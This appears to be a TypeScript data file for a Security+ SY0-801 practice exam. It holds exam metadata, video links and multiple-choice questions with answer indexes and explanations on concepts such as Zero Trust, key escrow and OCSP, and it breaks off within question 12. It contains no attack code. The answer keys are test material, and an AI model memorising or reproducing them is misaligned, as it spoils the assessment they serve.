// SY0-801 Security+ (V8) bank -- hand-maintained (authored via the content pipeline).
// Video map: Professor Messer SY0-801 course, still being released (25 videos,
// objectives 1.1-2.3, as of 2026-12-14). Questions for later objectives link the
// matching SY0-701 video as a stand-in (URL contains /sy0-701/), keyed under the
// question's SY0-801 domain; swap each one when the SY0-801 lesson is published.
// Those videos carry `s: "SY0-701"`, which the UI shows next to the link.
// PBQs were written for SY0-801 (not copied from SY0-701); where V8 changed a
// process, such as incident response, the PBQs avoid the V7 version of it.
// Objectives: CompTIA SY0-801 exam objectives v2.0, used as an authoring
// blueprint only (never reproduced).
import type { ExamDef } from "./types"

export const exam: ExamDef = {
 "id": "sy0-801",
 "vendor": "comptia",
 "scale": {
  "max": 900,
  "pass": 750
 },
 "cert": "CompTIA",
 "name": "Security+",
 "code": "SY0-801",
 "blurb": "Security concepts, threats and attacks, architecture, operations, and program management. The newest version, which CompTIA recommends.",
 "domains": {
  "1": "General Security Concepts",
  "2": "Threats, Vulnerabilities & Attacks",
  "3": "Security Architecture",
  "4": "Security Operations",
  "5": "Program Management & Oversight"
 },
 "examSplit": {
  "1": 0.16,
  "2": 0.24,
  "3": 0.19,
  "4": 0.27,
  "5": 0.14
 },
 "examMC": 60,
 "examPBQ": 4,
 "examMinutes": 90,
 "videos": {
  "defense-in-depth": {
   "n": "Defense in Depth",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/defense-in-depth-sy0-801/",
   "d": 1
  },
  "the-cia-triad": {
   "n": "The CIA Triad",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/the-cia-triad-sy0-801/",
   "d": 1
  },
  "authentication-authorization-and-accounting": {
   "n": "Authentication, Authorization, and Accounting",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/authentication-authorization-and-accounting-sy0-801/",
   "d": 1
  },
  "non-repudiation": {
   "n": "Non-repudiation",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/non-repudiation-sy0-801/",
   "d": 1
  },
  "zero-trust": {
   "n": "Zero Trust",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/zero-trust-sy0-801/",
   "d": 1
  },
  "security-controls": {
   "n": "Security Controls",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/security-controls-sy0-801/",
   "d": 1
  },
  "change-management": {
   "n": "Change Management",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/change-management-sy0-801/",
   "d": 1
  },
  "technical-change-management": {
   "n": "Technical Change Management",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/technical-change-management-sy0-801/",
   "d": 1
  },
  "public-key-infrastructure": {
   "n": "Public Key Infrastructure",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/public-key-infrastructure-sy0-801/",
   "d": 1
  },
  "certificates": {
   "n": "Certificates",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/certificates-sy0-801/",
   "d": 1
  },
  "encrypting-data": {
   "n": "Encrypting Data",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/encrypting-data-sy0-801/",
   "d": 1
  },
  "key-exchange": {
   "n": "Key Exchange",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/key-exchange-sy0-801/",
   "d": 1
  },
  "hashing-and-digital-signatures": {
   "n": "Hashing and Digital Signatures",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/hashing-and-digital-signatures-sy0-801/",
   "d": 1
  },
  "obfuscation": {
   "n": "Obfuscation",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/obfuscation-sy0-801/",
   "d": 1
  },
  "threat-intelligence": {
   "n": "Threat Intelligence",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-intelligence-sy0-801/",
   "d": 2
  },
  "analyzing-vulnerabilities": {
   "n": "Analyzing Vulnerabilities",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/analyzing-vulnerabilities-sy0-801/",
   "d": 2
  },
  "threat-actors": {
   "n": "Threat Actors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/threat-actors-sy0-801/",
   "d": 2
  },
  "advanced-persistent-threats": {
   "n": "Advanced Persistent Threats",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/advanced-persistent-threats-sy0-801/",
   "d": 2
  },
  "message-threat-vectors": {
   "n": "Message Threat Vectors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/message-threat-vectors-sy0-801/",
   "d": 2
  },
  "image-threat-vectors": {
   "n": "Image Threat Vectors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/image-threat-vectors-sy0-801/",
   "d": 2
  },
  "attachment-threat-vectors": {
   "n": "Attachment Threat Vectors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/attachment-threat-vectors-sy0-801/",
   "d": 2
  },
  "browser-threat-vectors": {
   "n": "Browser Threat Vectors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/browser-threat-vectors-sy0-801/",
   "d": 2
  },
  "network-threat-vectors": {
   "n": "Network Threat Vectors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/network-threat-vectors-sy0-801/",
   "d": 2
  },
  "remote-access-threat-vectors": {
   "n": "Remote Access Threat Vectors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/remote-access-threat-vectors-sy0-801/",
   "d": 2
  },
  "endpoint-threat-vectors": {
   "n": "Endpoint Threat Vectors",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/endpoint-threat-vectors-sy0-801/",
   "d": 2
  },
  "hardware-vulnerabilities": {
   "n": "Hardware Vulnerabilities",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/hardware-vulnerabilities-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "operating-system-vulnerabilities": {
   "n": "Operating System Vulnerabilities",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/operating-system-vulnerabilities-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "misconfiguration-vulnerabilities": {
   "n": "Misconfiguration Vulnerabilities",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/misconfiguration-vulnerabilities-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "race-conditions": {
   "n": "Race Conditions",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/race-conditions-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "malicious-updates": {
   "n": "Malicious Updates",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/malicious-updates-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "cryptographic-attacks": {
   "n": "Cryptographic Attacks",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cryptographic-attacks-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "identity-and-access-management-d2": {
   "n": "Identity and Access Management",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "common-threat-vectors": {
   "n": "Common Threat Vectors",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/common-threat-vectors-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "securing-wireless-and-mobile-d2": {
   "n": "Securing Wireless and Mobile",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/securing-wireless-and-mobile-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "viruses-and-worms": {
   "n": "Viruses and Worms",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/viruses-and-worms-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "other-malware-types": {
   "n": "Other Malware Types",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/other-malware-types-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "an-overview-of-malware": {
   "n": "An Overview of Malware",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/an-overview-of-malware-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "physical-attacks": {
   "n": "Physical Attacks",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/physical-attacks-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "on-path-attacks": {
   "n": "On-path Attacks",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/on-path-attacks-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "dns-attacks": {
   "n": "DNS Attacks",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/dns-attacks-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "phishing": {
   "n": "Phishing",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/phishing-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "impersonation-d2": {
   "n": "Impersonation",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/impersonation-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "indicators-of-compromise": {
   "n": "Indicators of Compromise",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/indicators-of-compromise-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "application-attacks": {
   "n": "Application Attacks",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/application-attacks-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "password-attacks": {
   "n": "Password Attacks",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/password-attacks-sy0-701/",
   "d": 2,
   "s": "SY0-701"
  },
  "cloud-infrastructures": {
   "n": "Cloud Infrastructures",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/cloud-infrastructures-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "network-infrastructure-concepts": {
   "n": "Network Infrastructure Concepts",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/network-infrastructure-concepts-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "other-infrastructure-concepts": {
   "n": "Other Infrastructure Concepts",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/other-infrastructure-concepts-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "states-of-data": {
   "n": "States of Data",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/states-of-data-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "infrastructure-considerations": {
   "n": "Infrastructure Considerations",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/infrastructure-considerations-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "secure-infrastructures": {
   "n": "Secure Infrastructures",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-infrastructures-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "firewall-types-d3": {
   "n": "Firewall Types",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/firewall-types-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "network-appliances": {
   "n": "Network Appliances",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/network-appliances-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "intrusion-prevention": {
   "n": "Intrusion Prevention",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/intrusion-prevention-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "port-security": {
   "n": "Port Security",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/port-security-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "secure-communication": {
   "n": "Secure Communication",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-communication-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "secure-protocols": {
   "n": "Secure Protocols",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/secure-protocols-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "access-controls-d3": {
   "n": "Access Controls",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/access-controls-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "data-types-and-classifications": {
   "n": "Data Types and Classifications",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/data-types-and-classifications-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "protecting-data": {
   "n": "Protecting Data",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/protecting-data-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "obfuscation-d3": {
   "n": "Obfuscation",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/obfuscation-sy0-801/",
   "d": 3
  },
  "hashing-and-digital-signatures-d3": {
   "n": "Hashing and Digital Signatures",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/hashing-and-digital-signatures-sy0-801/",
   "d": 3
  },
  "data-roles-and-responsibilities": {
   "n": "Data Roles and Responsibilities",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/data-roles-and-responsibilities-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "resiliency": {
   "n": "Resiliency",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/resiliency-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "backups": {
   "n": "Backups",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/backups-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "recovery-testing": {
   "n": "Recovery Testing",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/recovery-testing-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "power-resiliency": {
   "n": "Power Resiliency",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/power-resiliency-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "business-impact-analysis-d3": {
   "n": "Business Impact Analysis",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/business-impact-analysis-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "capacity-planning": {
   "n": "Capacity Planning",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/capacity-planning-sy0-701/",
   "d": 3,
   "s": "SY0-701"
  },
  "hardening-techniques": {
   "n": "Hardening Techniques",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/hardening-techniques-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "mitigation-techniques": {
   "n": "Mitigation Techniques",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/mitigation-techniques-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "segmentation-and-access-control": {
   "n": "Segmentation and Access Control",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/segmentation-and-access-control-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "deception-and-disruption": {
   "n": "Deception and Disruption",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/deception-and-disruption-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "endpoint-security": {
   "n": "Endpoint Security",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/endpoint-security-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "wireless-security-settings": {
   "n": "Wireless Security Settings",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/wireless-security-settings-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "monitoring-data": {
   "n": "Monitoring Data",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/monitoring-data-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "web-filtering": {
   "n": "Web Filtering",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/web-filtering-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "email-security": {
   "n": "Email Security",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/email-security-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "firewall-types-d4": {
   "n": "Firewall Types",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/firewall-types-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "asset-management-d4": {
   "n": "Asset Management",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "vulnerability-scanning": {
   "n": "Vulnerability Scanning",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-scanning-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "analyzing-vulnerabilities-d4": {
   "n": "Analyzing Vulnerabilities",
   "u": "https://www.professormesser.com/sy0-801-certification-course/sy0-801-security-plus-course/analyzing-vulnerabilities-sy0-801/",
   "d": 4
  },
  "penetration-testing-d4": {
   "n": "Penetration Testing",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-testing-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "vulnerability-remediation": {
   "n": "Vulnerability Remediation",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/vulnerability-remediation-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "security-monitoring": {
   "n": "Security Monitoring",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-monitoring-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "security-tools": {
   "n": "Security Tools",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-tools-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "log-data": {
   "n": "Log Data",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/log-data-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "identity-and-access-management-d4": {
   "n": "Identity and Access Management",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/identity-and-access-management-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "access-controls-d4": {
   "n": "Access Controls",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/access-controls-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "multifactor-authentication": {
   "n": "Multifactor Authentication",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/multifactor-authentication-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "password-security": {
   "n": "Password Security",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/password-security-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "scripting-and-automation": {
   "n": "Scripting and Automation",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/scripting-and-automation-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "incident-response": {
   "n": "Incident Response",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-response-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "incident-planning": {
   "n": "Incident Planning",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/incident-planning-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "digital-forensics": {
   "n": "Digital Forensics",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/digital-forensics-sy0-701/",
   "d": 4,
   "s": "SY0-701"
  },
  "security-standards": {
   "n": "Security Standards",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-standards-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "security-procedures": {
   "n": "Security Procedures",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-procedures-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "security-policies": {
   "n": "Security Policies",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-policies-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "penetration-testing-d5": {
   "n": "Penetration Testing",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-testing-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "securing-wireless-and-mobile-d5": {
   "n": "Securing Wireless and Mobile",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/securing-wireless-and-mobile-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "asset-management-d5": {
   "n": "Asset Management",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/asset-management-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "risk-analysis": {
   "n": "Risk Analysis",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-analysis-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "risk-management-strategies": {
   "n": "Risk Management Strategies",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-management-strategies-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "business-impact-analysis-d5": {
   "n": "Business Impact Analysis",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/business-impact-analysis-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "risk-management": {
   "n": "Risk Management",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/risk-management-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "third-party-risk-assessment": {
   "n": "Third-party Risk Assessment",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/third-party-risk-assessment-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "agreement-types": {
   "n": "Agreement Types",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/agreement-types-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "compliance": {
   "n": "Compliance",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/compliance-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "privacy": {
   "n": "Privacy",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/privacy-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "security-considerations": {
   "n": "Security Considerations",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-considerations-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "penetration-tests": {
   "n": "Penetration Tests",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/penetration-tests-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "audits-and-assessments": {
   "n": "Audits and Assessments",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/audits-and-assessments-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "gap-analysis": {
   "n": "Gap Analysis",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/gap-analysis-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "security-awareness": {
   "n": "Security Awareness",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/security-awareness-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "user-training": {
   "n": "User Training",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/user-training-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  },
  "impersonation-d5": {
   "n": "Impersonation",
   "u": "https://www.professormesser.com/security-plus/sy0-701/sy0-701-video/impersonation-sy0-701/",
   "d": 5,
   "s": "SY0-701"
  }
 },
 "questions": [
  {
   "id": 1,
   "t": "defense-in-depth",
   "x": "A company protects its customer database with a perimeter firewall, network segmentation, host-based firewalls on the database servers, encryption at rest, and role-based access to individual tables. If an attacker gets past the perimeter firewall, the other measures still stand between the attacker and the data. Which security concept does this design apply?",
   "o": [
    "Security through obscurity",
    "Defense in depth",
    "Least privilege",
    "Non-repudiation"
   ],
   "a": 1,
   "e": "Defense in depth layers several independent controls, so bypassing one of them does not expose the asset. The role-based table access applies least privilege, but that is only one of the layers; the design as a whole stacks controls so no single failure is enough.",
   "d": 1
  },
  {
   "id": 2,
   "t": "security-controls",
   "x": "A legacy controller on a factory floor cannot be patched because its vendor no longer supports it. Until it is replaced, the security team places it on its own VLAN and allows traffic only from one management workstation. Which control type does this isolation represent?",
   "o": [
    "Compensating",
    "Directive",
    "Corrective",
    "Deterrent"
   ],
   "a": 0,
   "e": "A compensating control is an alternative measure used when the expected control, here a patch, cannot be applied; isolating the controller reduces the risk the missing patch leaves. Corrective controls restore systems after an incident, and nothing has happened yet in this scenario.",
   "d": 1
  },
  {
   "id": 3,
   "t": "authentication-authorization-and-accounting",
   "x": "After users sign in to the company VPN, the VPN concentrator sends each session's start time, duration, and amount of data transferred to a central logging server. Which part of the AAA framework do these records support?",
   "o": [
    "Authentication",
    "Accounting",
    "Attestation",
    "Authorization"
   ],
   "a": 1,
   "e": "Accounting records what authenticated users did, such as session times and data volumes, for auditing, reporting, and billing. Authorization decides what a user is allowed to reach after signing in; it grants or denies access but does not record usage.",
   "d": 1
  },
  {
   "id": 4,
   "t": "zero-trust",
   "x": "A company adopts Zero Trust principles. An employee whose laptop is already connected to the office network opens the internal finance application. How should the application handle this request?",
   "o": [
    "Verify the user and the device before granting this request",
    "Allow it, because the request comes from inside the network",
    "Allow it, because the laptop is a company-managed device",
    "Deny it until a firewall rule lists the laptop's IP address"
   ],
   "a": 0,
   "e": "Zero Trust removes trust based on network location: every request is evaluated on identity, device health, and context, even when it starts inside the office. Trusting a request because it comes from the internal network is the perimeter model that Zero Trust replaces.",
   "d": 1
  },
  {
   "id": 5,
   "t": "change-management",
   "x": "During an approved maintenance window, a team upgrades a web application. A minor defect appears after deployment, but the previous version cannot be restored because the database schema has already been migrated. The team fixes the defect with a small follow-up release instead. Which change management approach did the team use?",
   "o": [
    "Backout plan",
    "Standard operating procedure",
    "Impact analysis",
    "Fail forward"
   ],
   "a": 3,
   "e": "Failing forward resolves a problem introduced by a change by moving ahead with a fix rather than returning to the old state. A backout plan restores the previous version, which the schema migration ruled out in this case.",
   "d": 1
  },
  {
   "id": 6,
   "t": "change-management",
   "x": "Before approving a firewall rule change, the change advisory board asks which business units depend on the affected traffic and what would happen to them if the change caused an outage. Which part of the change process answers these questions?",
   "o": [
    "Maintenance window",
    "Version control",
    "Backout planning",
    "Impact analysis"
   ],
   "a": 3,
   "e": "Impact analysis identifies who and what a change affects and what happens if it fails, and the board uses it to approve or reject the request. Backout planning describes how to undo the change; it does not identify who depends on the affected service.",
   "d": 1
  },
  {
   "id": 7,
   "t": "technical-change-management",
   "x": "An administrator schedules a patch for a directory server. The change record lists three application servers that rely on the directory server for user sign-in and must be tested after the patch is applied. Which technical consideration does this part of the record address?",
   "o": [
    "Allow lists",
    "Legacy applications",
    "Dependencies",
    "Restricted activities"
   ],
   "a": 2,
   "e": "Dependencies are the services and systems that rely on the one being changed, so they may need restarts or testing of their own. Legacy applications are older software that may not support a change, and nothing here suggests the application servers are unsupported.",
   "d": 1
  },
  {
   "id": 8,
   "t": "public-key-infrastructure",
   "x": "A company requires that copies of the keys needed to decrypt its encrypted business records be held by a trusted third party, so the records can still be recovered if an employee leaves or loses a key. Which practice is this?",
   "o": [
    "Key exchange",
    "Key stretching",
    "Key escrow",
    "Certificate pinning"
   ],
   "a": 2,
   "e": "Key escrow stores copies of keys with a trusted party so encrypted data can be recovered when the original key holder is unavailable. Key stretching strengthens weak secrets such as passwords by running them through many rounds of hashing; it does not make a key recoverable.",
   "d": 1
  },
  {
   "id": 9,
   "t": "certificates",
   "x": "A browser needs to confirm that a web server's certificate has not been revoked. It wants the status of that one certificate in real time instead of downloading the certificate authority's full list of revoked certificates. Which method does it use?",
   "o": [
    "Online Certificate Status Protocol",
    "Certificate revocation list",
    "Certificate transparency log",
    "Certificate pinning"
   ],
   "a": 0,
   "e": "OCSP lets a client ask a responder for the status of a single certificate when it needs it. A certificate revocation list is the full list of revoked serial numbers that the client must download and search, which is what the browser wants to avoid here.",
   "d": 1
  },
  {
   "id": 10,
   "t": "certificates",
   "x": "A company runs www.example.com, shop.example.com, and mail.example.com, and it plans to add more subdomains next year. It wants one certificate that covers all of them, including the ones it adds later. Which type of certificate should it request?",
   "o": [
    "Self-signed",
    "Root",
    "Wildcard",
    "Code signing"
   ],
   "a": 2,
   "e": "A wildcard certificate for *.example.com covers any first-level subdomain, including ones created after it is issued. A self-signed certificate is not issued by a trusted certificate authority, so visitors' browsers would show warnings.",
   "d": 1
  },
  {
   "id": 11,
   "t": "encrypting-data",
   "x": "A hospital wants each patient's row in its patient database encrypted with a separate key, so that a flaw exposing one row does not expose any other patient's data. Which level of encryption meets this requirement?",
   "o": [
    "Full disk",
    "Database",
    "Record",
    "Volume"
   ],
   "a": 2,
   "e": "Record-level encryption protects individual rows, each with its own key, so exposing one does not expose the others. Database-level encryption protects the whole database with a shared key, so a flaw that reaches the decrypted data can expose every patient at once.",
   "d": 1
  },
  {
   "id": 12,
   "t": "hashing-and-digital-signatures",
   "x": "Two users chose the same password. An attacker who steals the password database finds that the stored hashes for the two accounts are different. What most likely explains the difference?",
   "o": [
    "The database used a different hash algorithm for each user",
    "Each password was encrypted with the user's public key",
